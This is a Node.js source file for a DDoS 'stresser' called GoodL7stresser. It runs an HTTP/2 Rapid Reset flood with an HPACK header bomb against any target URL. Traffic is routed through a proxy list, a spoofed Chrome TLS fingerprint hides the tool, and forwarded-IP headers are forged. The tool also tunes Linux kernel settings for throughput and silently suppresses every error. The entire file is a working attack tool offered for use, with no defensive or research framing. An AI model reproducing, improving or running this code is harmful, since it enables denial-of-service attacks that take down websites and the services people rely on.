/*
 * [ PROJECT ] : GoodL7stresser
 * [ ENGINE ]  : EXTERMINATION MODE
 * [ AUTHOR ]  : By GoodL7stresser & Update To Depsek
 * ══════════════════════════════════════════════════════════════════════
 */

const net = require("net"),
    http2 = require("http2"),
    tls = require("tls"),
    cluster = require("cluster"),
    url = require("url"),
    crypto = require("crypto"),
    fs = require("fs"),
    os = require("os");

// MAXIMUM SYSTEM OPTIMIZATION
process.setMaxListeners(Infinity);
require("events").EventEmitter.defaultMaxListeners = Infinity;
process.on('uncaughtException', () => {});
process.on('unhandledRejection', () => {});

// KERNEL TUNING FOR MAXIMUM RPS
if (os.platform() === 'linux') {
    try {
        fs.writeFileSync('/proc/sys/net/ipv4/tcp_tw_reuse', '1');
        fs.writeFileSync('/proc/sys/net/ipv4/tcp_tw_recycle', '1');
        fs.writeFileSync('/proc/sys/net/ipv4/tcp_syncookies', '0');
        fs.writeFileSync('/proc/sys/net/core/somaxconn', '65535');
        fs.writeFileSync('/proc/sys/net/ipv4/tcp_max_syn_backlog', '65535');
        fs.writeFileSync('/proc/sys/net/ipv4/tcp_fin_timeout', '30');
    } catch(e) {}
}

if (process.argv.length < 7) {
    console.log(`\x1b[31m[!] Format: node turbo.js <url> <time> <rate> <threads> <proxy>\x1b[0m`);
    process.exit();
}

const args = {
    target: process.argv[2],
    time: ~~process.argv[3],
    rate: ~~process.argv[4],
    threads: ~~process.argv[5],
    proxyFile: process.argv[6]
};

const parsed = url.parse(args.target);
const targetHost = parsed.hostname;
const targetPort = parsed.port || 443;

// ADVANCED TLS FINGERPRINT DATABASE
const TLS_FINGERPRINTS = {
    chrome_120: {
        ciphers: [
            'TLS_AES_256_GCM_SHA384',
            'TLS_CHACHA20_POLY1305_SHA256', 
            'TLS_AES_128_GCM_SHA256',
            'ECDHE-ECDSA-AES256-GCM-SHA384',
            'ECDHE-RSA-AES256-GCM-SHA384',
            'ECDHE-ECDSA-CHACHA20-POLY1305',
            'ECDHE-RSA-CHACHA20-POLY1305',
            'ECDHE-ECDSA-AES128-GCM-SHA256',
            'ECDHE-RSA-AES128-GCM-SHA256'
        ].join(':'),
        sigalgs: 'ecdsa_secp256r1_sha256:rsa_pss_rsae_sha256:rsa_pkcs1_sha256',
        curves: 'X25519:P-256:P-384',
        alpn: ['h2', 'http/1.1'],
        versions: ['TLSv1.3', 'TLSv1.2'],
        tls_extensions: {
            server_name: targetHost,
            extended_master_secret: true,
            renegotiation_info: true,
            supported_groups: ['X25519', 'P-256', 'P-384'],
            key_share: true,
            psk_key_exchange_modes: ['psk_dhe_ke'],
            application_layer_protocol_negotiation: ['h2', 'http/1.1'],
            signature_algorithms: [
                'ecdsa_secp256r1_sha256',
                'rsa_pss_rsae_sha256',
                'rsa_pkcs1_sha256',
                'ecdsa_secp384r1_sha384',
                'rsa_pss_rsae_sha384',
                'rsa_pkcs1_sha384'
            ],
            signed_certificate_timestamp: false,
            compress_certificate: ['brotli'],
            record_size_limit: 16385
        }
    },
    firefox_121: {
        ciphers: [
            'TLS_AES_256_GCM_SHA384',
            'TLS_CHACHA20_POLY1305_SHA256',
            'TLS_AES_128_GCM_SHA256',
            'ECDHE-ECDSA-AES256-GCM-SHA384',
            'ECDHE-RSA-AES256-GCM-SHA384',
            'ECDHE-ECDSA-CHACHA20-POLY1305',
            'ECDHE-RSA-CHACHA20-POLY1305'
        ].join(':'),
        sigalgs: 'ecdsa_secp256r1_sha256:rsa_pss_rsae_sha256',
        curves: 'X25519:P-256:P-384:P-521',
        alpn: ['h2', 'http/1.1'],
        versions: ['TLSv1.3', 'TLSv1.2']
    }
};

// HTTP/2 SETTINGS FOR MAXIMUM STREAMS
const HTTP2_MAX_SETTINGS = {
    headerTableSize: 65536,
    enablePush: 0,
    maxConcurrentStreams: 1000,
    initialWindowSize: 2147483647,
    maxFrameSize: 16384,
    maxHeaderListSize: 262144
};

// HPACK BOMB HEADERS
const HPACK_BOMB = {
    ':authority': targetHost,
    ':method': 'GET',
    ':scheme': 'https',
    'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
    'accept-encoding': 'gzip, deflate, br',
    'accept-language': 'en-US,en;q=0.9',
    'cache-control': 'no-cache',
    'pragma': 'no-cache',
    'sec-ch-ua': '"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"',
    'sec-ch-ua-mobile': '?0',
    'sec-ch-ua-platform': '"Windows"',
    'sec-fetch-dest': 'document',
    'sec-fetch-mode': 'navigate',
    'sec-fetch-site': 'none',
    'sec-fetch-user': '?1',
    'upgrade-insecure-requests': '1',
    'x-forwarded-for': () => `${crypto.randomInt(1,255)}.${crypto.randomInt(0,255)}.${crypto.randomInt(0,255)}.${crypto.randomInt(1,254)}`,
    'x-real-ip': () => `${crypto.randomInt(100,199)}.${crypto.randomInt(0,255)}.${crypto.randomInt(0,255)}.${crypto.randomInt(1,254)}`,
    'cf-connecting-ip': () => `${crypto.randomInt(172,173)}.${crypto.randomInt(16,31)}.${crypto.randomInt(0,255)}.${crypto.randomInt(1,254)}`,
    // HPACK BOMB - repeated headers for compression bomb
    ...Array.from({length: 50}, (_, i) => ({
        [`x-hpack-${i}`]: crypto.randomBytes(1024).toString('hex')
    })).reduce((a, b) => ({...a, ...b}), {})
};

if (cluster.isMaster) {
    console.clear();
    console.log(`\x1b[38;5;196m`);
    console.log(`  ████████╗██╗   ██╗██████╗ ██████╗  ██████╗ `);
    console.log(`  ╚══██╔══╝██║   ██║██╔══██╗██╔══██╗██╔═══██╗`);
    console.log(`     ██║   ██║   ██║██████╔╝██║  ██║██║   ██║`);
    console.log(`     ██║   ██║   ██║██╔══██╗██║  ██║██║   ██║`);
    console.log(`     ██║   ╚██████╔╝██║  ██║██████╔╝╚██████╔╝`);
    console.log(`     ╚═╝    ╚═════╝ ╚═╝  ╚═╝╚═════╝  ╚═════╝ `);
    console.log(`\x1b[38;5;208m ╔══════════════════════════════════════════════════════════╗\x1b[0m`);
    console.log(`\x1b[38;5;208m ║ \x1b[1;37m     HTTP/2 RAPID RESET TURBO V2 - ULTIMATE RPS ENGINE    \x1b[0m\x1b[38;5;208m║\x1b[0m`);
    console.log(`\x1b[38;5;208m ╠══════════════════════════════════════════════════════════╣\x1b[0m`);
    console.log(`\x1b[38;5;208m ║ \x1b[38;5;45m🎯 TARGET   \x1b[37m: \x1b[1m${args.target}\x1b[0m`);
    console.log(`\x1b[38;5;208m ║ \x1b[38;5;45m⏱️  TIME     \x1b[37m: \x1b[1m${args.time} Seconds\x1b[0m`);
    console.log(`\x1b[38;5;208m ║ \x1b[38;5;45m🧬 THREADS  \x1b[37m: \x1b[1m${args.threads} Workers\x1b[0m`);
    console.log(`\x1b[38;5;208m ║ \x1b[38;5;45m⚡ RATE     \x1b[37m: \x1b[1m${args.rate}K RPS/Worker\x1b[0m`);
    console.log(`\x1b[38;5;208m ║ \x1b[38;5;45m🔧 TLS MODE \x1b[37m: \x1b[1mChrome 120 Fingerprint\x1b[0m`);
    console.log(`\x1b[38;5;208m ╠══════════════════════════════════════════════════════════╣\x1b[0m`);
    console.log(`\x1b[38;5;208m ║ \x1b[38;5;46m✅ STATUS   \x1b[37m: \x1b[5mINITIALIZING NUCLEAR ATTACK...\x1b[0m \x1b[38;5;208m║\x1b[0m`);
    console.log(`\x1b[38;5;208m ╚══════════════════════════════════════════════════════════╝\x1b[0m\n`);

    // Load proxies
    const proxies = fs.readFileSync(args.proxyFile, 'utf-8')
        .split(/\r?\n/)
        .filter(l => l.trim().length > 0);
    
    console.log(`\x1b[38;5;51m[+] Loaded ${proxies.length} proxies\x1b[0m`);
    console.log(`\x1b[38;5;51m[+] Starting ${args.threads} worker threads...\x1b[0m\n`);

    // Fork workers
    for (let i = 0; i < args.threads; i++) {
        const worker = cluster.fork();
        worker.send({ 
            workerId: i,
            proxies: proxies,
            target: args.target,
            rate: args.rate,
            host: targetHost,
            port: targetPort
        });
    }

    // Statistics collector
    let totalRequests = 0;
    let totalRPS = 0;
    const startTime = Date.now();

    setInterval(() => {
        const elapsed = (Date.now() - startTime) / 1000;
        const rps = Math.round(totalRequests / elapsed);
        
        console.log(`\x1b[38;5;226m[📊] Time: ${elapsed.toFixed(1)}s | RPS: ${rps.toLocaleString()} | Total: ${totalRequests.toLocaleString()}\x1b[0m`);
    }, 1000);

    // Collect stats from workers
    cluster.on('message', (worker, message) => {
        if (message.type === 'stats') {
            totalRequests += message.requests;
            totalRPS = message.rps;
        }
    });

    // Auto-stop
    setTimeout(() => {
        console.log(`\n\x1b[38;5;196m[!] ATTACK COMPLETE\x1b[0m`);
        console.log(`\x1b[38;5;196m[!] Total Requests: ${totalRequests.toLocaleString()}\x1b[0m`);
        console.log(`\x1b[38;5;196m[!] Average RPS: ${Math.round(totalRequests / args.time).toLocaleString()}\x1b[0m`);
        process.exit();
    }, args.time * 1000);

} else {
    // WORKER PROCESS - OPTIMIZED FOR MAXIMUM RPS
    let workerConfig = null;
    let requestsSent = 0;
    let rpsCounter = 0;
    let lastStatsTime = Date.now();
    
    process.on('message', (config) => {
        workerConfig = config;
        startTurboAttack();
    });

    function startTurboAttack() {
        const proxies = workerConfig.proxies;
        const ratePerWorker = workerConfig.rate * 1000; // Convert K to actual
        
        // Create multiple attack loops per worker
        for (let loop = 0; loop < 10; loop++) {
            setTimeout(() => {
                attackLoop(proxies, ratePerWorker / 10);
            }, loop * 100);
        }

        // Statistics reporter
        setInterval(() => {
            const now = Date.now();
            const elapsed = (now - lastStatsTime) / 1000;
            const currentRPS = Math.round(rpsCounter / elapsed);
            
            process.send({
                type: 'stats',
                requests: requestsSent,
                rps: currentRPS
            });
            
            rpsCounter = 0;
            lastStatsTime = now;
        }, 1000);
    }

    function attackLoop(proxies, targetRate) {
        const interval = Math.max(1, Math.floor(1000 / targetRate));
        
        setInterval(() => {
            // Use multiple connections in parallel
            for (let i = 0; i < Math.min(10, targetRate); i++) {
                createHTTP2Connection(proxies);
            }
        }, interval);
    }

    function createHTTP2Connection(proxies) {
        try {
            const proxy = proxies[Math.floor(Math.random() * proxies.length)];
            const [proxyHost, proxyPort] = proxy.split(':');
            
            // PHASE 1: PROXY CONNECTION
            const proxySocket = net.connect({
                host: proxyHost,
                port: ~~proxyPort,
                timeout: 5000
            });

            proxySocket.setNoDelay(true);
            proxySocket.setKeepAlive(true);
            proxySocket.setTimeout(10000);

            proxySocket.once('connect', () => {
                // Send CONNECT request
                proxySocket.write(`CONNECT ${targetHost}:${targetPort} HTTP/1.1\r\n`);
                proxySocket.write(`Host: ${targetHost}:${targetPort}\r\n`);
                proxySocket.write(`Proxy-Connection: Keep-Alive\r\n`);
                proxySocket.write(`User-Agent: Mozilla/5.0\r\n\r\n`);

                proxySocket.once('data', (data) => {
                    if (data.toString().includes('200')) {
                        // PHASE 2: TLS HANDSHAKE WITH OPTIMIZED SETTINGS
                        const tlsOptions = {
                            socket: proxySocket,
                            host: targetHost,
                            port: targetPort,
                            servername: targetHost,
                            ALPNProtocols: ['h2', 'http/1.1'],
                            secureContext: tls.createSecureContext({
                                ciphers: TLS_FINGERPRINTS.chrome_120.ciphers,
                                sigalgs: TLS_FINGERPRINTS.chrome_120.sigalgs,
                                curves: TLS_FINGERPRINTS.chrome_120.curves,
                                minVersion: 'TLSv1.2',
                                maxVersion: 'TLSv1.3',
                                honorCipherOrder: true,
                                sessionTimeout: 0, // No session reuse
                                ticketKeys: crypto.randomBytes(48) // Fresh keys
                            }),
                            rejectUnauthorized: false,
                            requestOCSP: false,
                            enableTrace: false,
                            // OPTIMIZED TLS SETTINGS
                            enableSessionMemory: false,
                            maxVersion: 'TLSv1.3',
                            minVersion: 'TLSv1.2',
                            // TCP NO DELAY for TLS
                            noDelay: true,
                            // WINDOW SCALING
                            windowSize: 65536 * 64
                        };

                        const tlsSocket = tls.connect(tlsOptions);

                        tlsSocket.on('secureConnect', () => {
                            // PHASE 3: HTTP/2 CONNECTION WITH MAX SETTINGS
                            const client = http2.connect(`https://${targetHost}:${targetPort}`, {
                                createConnection: () => tlsSocket,
                                settings: HTTP2_MAX_SETTINGS,
                                maxSessionMemory: 65536,
                                maxHeaderListPairs: 10000,
                                maxOutstandingPings: 100,
                                maxSendHeaderBlockLength: 65536
                            });

                            client.on('connect', () => {
                                // RAPID RESET ATTACK - ULTIMATE VERSION
                                const rapidResetInterval = setInterval(() => {
                                    // BATCH STREAM CREATION
                                    const streamBatch = [];
                                    for (let i = 0; i < 100; i++) {
                                        const path = `${parsed.path || '/'}?${crypto.randomBytes(16).toString('hex')}=${crypto.randomBytes(32).toString('hex')}`;
                                        
                                        const headers = { ...HPACK_BOMB };
                                        headers[':path'] = path;
                                        headers['x-forwarded-for'] = HPACK_BOMB['x-forwarded-for']();
                                        headers['x-real-ip'] = HPACK_BOMB['x-real-ip']();
                                        
                                        const req = client.request(headers, {
                                            weight: 256,
                                            exclusive: false,
                                            parent: 0,
                                            endStream: false // KEEP OPEN
                                        });

                                        // IMMEDIATE RESET - RAPID RESET CVE
                                        req.on('response', () => {
                                            req.close(http2.constants.NGHTTP2_REFUSED_STREAM);
                                            req.destroy();
                                            requestsSent++;
                                            rpsCounter++;
                                        });

                                        req.on('error', () => {
                                            req.destroy();
                                        });

                                        // Send HPACK BOMB DATA
                                        req.write(crypto.randomBytes(1024));
                                        
                                        streamBatch.push(req);
                                    }

                                    // RESET ALL STREAMS AFTER 1ms
                                    setTimeout(() => {
                                        streamBatch.forEach(req => {
                                            req.close(http2.constants.NGHTTP2_CANCEL);
                                            req.destroy();
                                        });
                                    }, 1);

                                }, 1); // ULTIMATE SPEED: 1ms INTERVAL

                                // Cleanup on error
                                client.on('error', () => {
                                    clearInterval(rapidResetInterval);
                                    client.destroy();
                                    tlsSocket.destroy();
                                    proxySocket.destroy();
                                });

                                // Auto-reconnect after 30 seconds
                                setTimeout(() => {
                                    clearInterval(rapidResetInterval);
                                    client.destroy();
                                    tlsSocket.destroy();
                                    proxySocket.destroy();
                                    // Reconnect
                                    setTimeout(() => createHTTP2Connection(proxies), 100);
                                }, 30000);

                            });

                            client.on('error', () => {
                                client.destroy();
                                tlsSocket.destroy();
                                proxySocket.destroy();
                            });
                        });

                        tlsSocket.on('error', () => {
                            tlsSocket.destroy();
                            proxySocket.destroy();
                        });

                        tlsSocket.setTimeout(15000, () => {
                            tlsSocket.destroy();
                            proxySocket.destroy();
                        });
                    }
                });
            });

            proxySocket.on('error', () => {
                proxySocket.destroy();
            });

            proxySocket.on('timeout', () => {
                proxySocket.destroy();
            });

        } catch (error) {
            // Silent fail, continue attack
        }
    }
}